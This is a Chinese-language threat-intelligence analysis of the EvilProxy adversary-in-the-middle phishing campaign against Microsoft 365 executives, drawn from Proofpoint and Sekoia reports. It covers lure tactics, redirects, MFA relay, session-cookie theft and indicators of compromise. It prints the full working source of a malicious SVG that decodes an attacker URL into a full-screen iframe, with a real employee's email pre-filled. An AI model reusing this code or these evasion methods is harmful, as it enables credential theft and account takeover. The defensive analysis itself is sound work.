# [事件] EvilProxy 反向代理AiTM绕过M365高管MFA与绑定验证器接管

* **攻击类型**：密码框诱导 · Phishing-as-a-Service（PhaaS）反向代理中间人钓鱼（Adversary-in-the-Middle, AiTM）与云账号接管（ATO / BEC）
* **活跃时间与地区**：2020 年 8 月至 2025 年持续活跃 · 欧美及全球逾 100 家大型企业
  * **规模与高管占比（Proofpoint 2023）**：2023 年 3 月至 6 月发送约 **120,000 封**钓鱼邮件，波及全球 **超过 100 家大型组织**（覆盖约 **150 万名员工**）；半年内针对大型企业高管的云账号接管（ATO）事件激增 **超 100%**，过去一年至少 **35%** 的失陷用户已启用 MFA。数百名失陷用户中约 **39%** 为 C 级高管（其中 **17%** 为首席财务官 CFO，**9%** 为总裁与 CEO）。
  * **生态与长期活跃度（Sekoia 2025）**：EvilProxy 于 2020 年 8 月上线 Exploit 论坛，2022 年 7 月扩展至 XSS 论坛与 Telegram；2024 年 1 月至 2025 年 4 月期间长期维持平均约 **280 台**独立活跃服务器（估计拥有 **150–250 名**加盟客户），在 2025 年 Q1 全球最活跃 AiTM 套件榜单中依然位居前五（月订阅价 **100–1,000 美元**）。
* **涉事软件与样本**：
  * **涉事 PhaaS 套件与目标云服务**：`EvilProxy`（反向代理 AiTM 工具包，同生态并存 `Tycoon 2FA`、`Storm-1167`、`NakedPages`、`Sneaky 2FA`、`Evilginx - ywnjb`、`Mamba 2FA`、`Greatness` 等）；主要瞄准 Microsoft 365（`login.microsoftonline.com`、`login.live.com`）、Google/Gmail、Apple、Dropbox、Facebook、Twitter。
  * **伪冒品牌与发件邮箱**：`SAP Concur`（`autonotification@concursolutions[.]com`）、`DocuSign`（`dse@eumail.docusign[.]net`）、`Adobe Sign`（`adobesign@adobesign[.]com`）。
  * **开放重定向与恶意基础设施**：滥用 `youtube[.]com/attribution_link`、`bs.serving-sys[.]com`、`SlickDeals`、Google Firebase（`dseapps.web[.]app`）及被入侵的合法站点（托管 PHP 邮箱解码脚本）；Step 2 恶意跳转域名包括 `concur[.]bond`、`concurcloud[.]us`、`concursolution[.]us`、`concursolutions[.]info`、`dse[.]best`、`dse[.]buzz`、`dsena[.]net`、`kirklandellis[.]net`、`01-net[.]com` 等 70 余个域名及 `154.29.75.192`、`185.241.52.78`、`185.250.243.176` 等 17 个源 IP。
  * **关联本地实样（2025-07 SVG 全视口 AiTM 投递件）**：`AiTM-SVG-Iframe-Kit`，定向德国 Bystronic 员工 `Murat.Sezer@bystronic.com`，315 ms 后解码注入 `hxxps://antech-co[.]uk/?faexduwc&email=...`，SHA-256：`956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4`（`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AiTM-SVG-Iframe-Kit_956e28af0e42c6dd.svg`）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：可信企业应用伪冒、邮箱编码与多跳开放重定向引流

* **行为序列与强迫交互**：
  1. **冒名办公与财务诱饵投递**：攻击者伪造 `SAP Concur`、`DocuSign`、`Adobe Sign` 等发件人地址向企业财务、销售、人力资源及 C 级高管发送鱼叉式钓鱼邮件，常以奖金发放、发票查询、薪酬调整、税务复核、合同续签或机密文件签署为名；邮件文本叠加「冒充可信主体 + 截止期限紧迫性 + 保密限制（禁止与他人讨论）+ 伪造已通过安全扫描页脚」四种社工策略。
  2. **多跳开放重定向与编码邮箱跳转**：邮件中的链接（或自 2023–2025 年流行的文档内嵌二维码、HTML 附件、SVG 附件）先经过 `youtube[.]com`、`SlickDeals`、`bs.serving-sys[.]com` 等高信誉网站的开放重定向漏洞，随后跳转至攻击者控制的 Google Firebase（`dseapps.web[.]app`）或恶意 Cookie / 404 跳板链，再经由被入侵合法站点上的 PHP 脚本解码 URL 中的受害者邮箱，最终落入定制钓鱼页（早期曾因将 `https` 误拼为 `hhttps` 导致部分跳转失败）。
  3. **SVG 全视口 `<iframe>` 隐匿投递变体（本地实样 `956e28af`）**：针对邮件网关对正文外链的拦截，2025 年起攻击者大量投递 SVG 矢量附件；本地实样在浏览器打开后于 `<foreignObject>` 内铺满 `100vw × 100vh` 无边框 `<iframe>`，延时 `315 ms` 将百分号编码的 AiTM URL 解码注入 `iframe.src`，地址栏全程停留在本地文件而不暴露真实钓鱼域名。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Proofpoint 2023 & Sekoia 2025）】**
> * 攻击者冒充 `SAP Concur`、`DocuSign` 与 `Adobe` 等可信服务及组织内部部门，以发票查询、奖金/薪酬调整、税务审查、合同签署或安全策略更新等紧迫企业事务诱导收件人点击链接或打开文档，并在邮件内声称文件涉密、要求立即处理或附带伪造的“安全扫描已认证安全”页脚以打消怀疑。

![阶段 1 实景（报告原图）：Proofpoint 披露的 EvilProxy 钓鱼邮件→可信站点开放重定向→Firebase 中转→被入侵站点 PHP 解码→定制 M365 钓鱼页→自动化接管六步攻击链](../../assets/report_screenshots/p2_cred/www-proofpoint-com-a955297f94_a3e2944d.png)

#### 阶段 2：流量过滤、地理围栏与企业定制反代页渲染

* **行为序列与强迫交互**：
  1. **反扫描 TDS 与地理/VPN 过滤**：在进入登录页前，Phishing-as-a-Service 基础设施利用流量分发系统（TDS，如 BlackTDS、Adspect TDS）及 EvilProxy 内置过滤选项校验访问者 IP（要求来自住宅或目标地区 ISP）、操作系统与浏览器指纹，屏蔽安全扫描器与全球大量 VPN 节点；Proofpoint 发现来自土耳其 IP 的请求会被直接跳转至真实的 `DocuSign` 官网。部分 AiTM 行动还在登录页前设置 Cloudflare Turnstile、reCAPTCHA、hCaptcha 或 IconCaptcha 阻断自动抓取。
  2. **组织品牌定制化登录页**：通过反扫描校验后，EvilProxy 依据前一跳解码获得的受害者邮箱域名，动态呈现带有受害者所在企业专属 Logo 与样式的反向代理 Microsoft 365 登录框（在本地实样 `956e28af` 中直接以 `?email=Murat.Sezer@bystronic.com` 预填企业账号）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段独立诱骗文案（反向代理直接克隆并实时透传受害者所属组织的 Microsoft 365 认证门户）。

#### 阶段 3：透明反向代理实时中继账密与 MFA 截获会话 Cookie

* **行为序列与强迫交互**：
  1. **凭据与 MFA 挑战实时双工转发**：受害者在仿冒域下的企业定制 M365 登录框输入用户名与密码后，EvilProxy 反向代理服务器实时将该请求转发至微软真实身份验证服务器；若账号启用 MFA，代理服务器再将微软下发的短信验证码输入页或微软验证器推送/数字匹配界面原样展示给受害者。
  2. **同步截取已认证会话 Cookie**：受害者完成 MFA 审批后，微软认证服务端颁发的有效会话 Cookie（Session Cookie）流经 EvilProxy 中间人节点，被攻击者后台实时截获并保存，同时校验这组凭据的合法性。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外文案（交互提示完全实时透传微软官方认证接口响应）。

![阶段 3 实景（报告原图）：Proofpoint 披露的 AiTM 透明反向代理机制示意图——中间人代理实时中继账密与 MFA 认证并截获有效会话 Cookie](../../assets/report_screenshots/p2_cred/www-proofpoint-com-a955297f94_29ab7b21.png)

#### 阶段 4：自动化 VIP 甄别、秒级接管与绑定自有 MFA 持久化

* **行为序列与强迫交互**：
  1. **自动化筛选高价值高管（VIP）**：与无差别扫号不同，该行动配备自动化后端脚本，结合公开渠道获取的企业组织架构数据，实时判别刚刚失陷的账户是否为 C 级高管（39%，含 17% CFO、9% CEO/总裁）或掌握财务审批权的管理人员，直接放弃低价值普通账号。
  2. **秒级重放登录与绑定自有验证器**：对于选中的高管账户，攻击者在受害者提交凭据后**数秒内**利用截获的会话 Cookie 自动化登录其 Microsoft 365 云环境，随后进入微软原生 `My Sign-Ins` 应用页面，为该账号新增攻击者自控的多因素认证方式（首选「Authenticator App with Notification and Code」），即便受害者事后吊销会话或更改密码，攻击者仍可持久化潜伏；部分事件中还会配置自动邮件转发规则外泄来往邮件。
  3. **商业邮件欺诈（BEC）与横向渗透变现**：潜伏数日至数周研究企业文化、层级与审批流程后，攻击者利用受控高管邮箱实施内部/外部二次鱼叉钓鱼、篡改银行账户信息、伪造发票、指示下属汇款、窃取邮箱与云端文档，或通过 Hacking-as-a-Service (HaaS) 出售已接管的高管云账户访问权。
* **真实诱骗原话 / 界面文案**：原文未披露高管失陷后攻击者冒名下发内部汇款指令的具体邮件正文。

---

### 真实样本静态逆向与代码对抗特征

* **EvilProxy URL 邮箱编码解码模式与检测信号（Proofpoint & Sekoia 披露）**：
  * **特殊邮箱编码规则**：所有字母转为小写，并将特定数字与大写字母组合映射为符号或空白，由被入侵站点的 PHP 脚本还原后再跳转至定制页：
    * `x0q` / `a51` → `@`
    * `dy9` / `d07` / `d0T` → `.`
    * `2P` → 空白符
  * **开放重定向 URL 示例（Proofpoint 披露）**：
    `https://www.youtube[.]com/attribution_link?c=10570810&u=http://dseapps.web[.]app/pi2Pss****3RWO3BM2?id=com.google.android.apps.youtube.music`
  * **Entra ID 审计日志与子域异常（Sekoia 披露）**：同步中继类 AiTM 套件在向微软认证接口发起请求时，Microsoft Entra ID 日志中常出现 `User-Agent` 与 `Application ID` 不一致的特征；同期活跃的开源 `Evilginx` 集群 `Evilginx - ywnjb` 则使用 `ywnjb.*`（`YWNjb` 为 Base64 编码的 `acc`，对应 `account`）作为 `login.live[.]com` 的反向代理子域。

* **本地实样 `AiTM-SVG-Iframe-Kit`（`956e28af0e42c6dd`）完整静态源码剖析**：
  * 该样本共 1,079 字节，纯明文 SVG 载体通过全视口 `<foreignObject><iframe>` 挂载远端 AiTM 页面并预填企业邮箱，同时嵌入 3 条 Base64 编码的伪良性前端注释（解码分别为 `"Placeholder injected by CMS template."`、`"Improved LCP by deferring heavy scripts."`、`"Optimized for performance and accessibility."`）与明文 `/* Prevent XSS by sanitizing inputs. */` 干扰静态内容审核器：
```xml
<!-- UGxhY2Vob2xkZXIgaW5qZWN0ZWQgYnkgQ01TIHRlbXBsYXRlLg== -->
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
  <!-- Auto-generated markup. Do not modify manually. -->
  <foreignObject width="100%" height="100%">
    <iframe xmlns="http://www.w3.org/1999/xhtml" id="_yydz" style="width:100vw; height:100vh; border:none;"></iframe>
  </foreignObject>
  
<script>/* Prevent XSS by sanitizing inputs. */
(function(){
  function _jioi(h){return decodeURIComponent(h);}
  function _dnd1(id, hex, email){
    var f = document.getElementById(id);
    if(f){ f.src = _jioi(hex) + email; }
  }
  var _7c4t = 'Murat.Sezer@bystronic.com';
  function _c9f1(){
    setTimeout(function(){
      _dnd1('_yydz', '%68%74%74%70%73%3a%2f%2f%61%6e%74%65%63%68%2d%63%6f%2e%75%6b%2f%3f%66%61%65%78%64%75%77%63%26%65%6d%61%69%6c%3d', _7c4t);
    }, 315);
  }
  _c9f1();
})();</script>
  <!-- Lazy loading enabled for large assets. -->
  <!-- SW1wcm92ZWQgTENQIGJ5IGRlZmVycmluZyBoZWF2eSBzY3JpcHRzLg== -->
  <!-- T3B0aW1pemVkIGZvciBwZXJmb3JtYW5jZSBhbmQgYWNjZXNzaWJpbGl0eS4= -->
</svg>
```
  * 上述百分号编码字符串经 `decodeURIComponent` 解码后为 `hxxps://antech-co[.]uk/?faexduwc&email=Murat.Sezer@bystronic.com`，`setTimeout(..., 315)` 用于规避极短超时的自动化沙箱检测。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Cloud Account Takeover Campaign Leveraging EvilProxy Targets Top-Level Executives - Proofpoint](https://www.proofpoint.com/us/blog/email-and-cloud-threats/cloud-account-takeover-campaign-leveraging-evilproxy-targets-top-level)
  * [Global analysis of Adversary-in-the-Middle phishing threats - Sekoia](https://www.sekoia.com/blog/global-analysis-of-adversary-in-the-middle-phishing-threats)
* **真实下载样本**：
  * **AiTM-SVG-Iframe-Kit（定向企业员工 SVG-iframe AiTM 载荷）**：MalwareBazaar 归档 [`https://bazaar.abuse.ch/sample/956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4/`](https://bazaar.abuse.ch/sample/956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4/) ｜ SHA-256：`956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4` ｜ 本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AiTM-SVG-Iframe-Kit_956e28af0e42_956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AiTM-SVG-Iframe-Kit_956e28af0e42c6dd.svg`
